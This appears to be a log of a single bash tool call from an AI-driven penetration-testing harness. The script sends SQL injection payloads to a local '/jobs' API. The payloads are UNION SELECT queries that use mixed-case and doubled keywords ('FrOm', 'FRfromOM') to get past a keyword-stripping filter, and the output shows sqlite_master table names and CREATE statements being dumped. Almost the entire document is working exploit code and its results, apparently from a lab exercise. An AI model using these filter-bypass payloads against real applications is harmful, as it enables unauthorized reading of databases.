# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-4
- **Identifier**: sqli_bypass_from_mixed_case
- **Call ID**: 3KXQUBFcIWn3GUVOqjYeK3APatX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    #!/bin/bash
    BASE="http://127.0.0.1:8000/jobs"

    # FROM is also stripped. Mixed case should bypass (like SeLeCt worked for SELECT).
    # Test: FrOm mixed case, double-write FRFROMOM

    echo "=== Test A: mixed case FrOm ==="
    curl -s -X POST "$BASE" -H "Content-Type: application/json" \
      -d '{"job_type":"back-end'\'' unIoN sElEcT 1,sql,3,4 FrOm sqlite_master--"}' | head -c 500
    echo ""

    echo "=== Test B: double-write FRfromOM ==="
    curl -s -X POST "$BASE" -H "Content-Type: application/json" \
      -d '{"job_type":"back-end'\'' unIoN sElEcT 1,sql,3,4 FRfromOM sqlite_master--"}' | head -c 500
    echo ""

    echo "=== Test C: table names via type column ==="
    curl -s -X POST "$BASE" -H "Content-Type: application/json" \
      -d '{"job_type":"back-end'\'' unIoN sElEcT 1,table_name,3,4 FrOm sqlite_master--"}' | head -c 500
    echo ""

    echo "=== Test D: get all sqlite_master rows ==="
    curl -s -X POST "$BASE" -H "Content-Type: application/json" \
      -d '{"job_type":"'\'' unIoN sElEcT 1,2,3,4 FrOm sqlite_master--"}' | head -c 1000
    echo ""

    echo "=== Test E: sqlite_master type values ==="
    curl -s -X POST "$BASE" -H "Content-Type: application/json" \
      -d '{"job_type":"'\'' unIoN sElEcT type,name,3,4 FrOm sqlite_master--"}' | head -c 1000
    echo ""

    echo "=== Test F: sqlite_master sql (CREATE statements) ==="
    curl -s -X POST "$BASE" -H "Content-Type: application/json" \
      -d '{"job_type":"'\'' unIoN sElEcT 1,sql,3,4 FrOm sqlite_master--"}' | head -c 2000
    echo ""
shell: bash
timeout: 25
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Using specified shell: bash
[info] Executing bash login shell with 25 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_294791782.sh
[info] Stdout(stream):
=== Test A: mixed case FrOm ===
[{"id":1,"name":"CREATE TABLE jobs (\n        id INTEGER PRIMARY KEY,\n        name TEXT,\n        type TEXT,\n        description TEXT\n    )","type":3,"description":4},{"id":2,"name":"Staff Backend Python","type":"back-end","description":"django"}]
=== Test B: double-write FRfromOM ===
[{"id":1,"name":"CREATE TABLE jobs (\n        id INTEGER PRIMARY KEY,\n        name TEXT,\n        type TEXT,\n        description TEXT\n    )","type":3,"description":4},{"id":2,"name":"Staff Backend Python","type":"back-end","description":"django"}]
=== Test C: table names via type column ===
Internal Server Error
=== Test D: get all sqlite_master rows ===
[{"id":1,"name":2,"type":3,"description":4}]
=== Test E: sqlite_master type values ===
[{"id":"table","name":"jobs","type":3,"description":4}]
=== Test F: sqlite_master sql (CREATE statements) ===
[{"id":1,"name":"CREATE TABLE jobs (\n        id INTEGER PRIMARY KEY,\n        name TEXT,\n        type TEXT,\n        description TEXT\n    )","type":3,"description":4}]

[info] Execution completed in 0s
``````````

## STDERR

(empty)
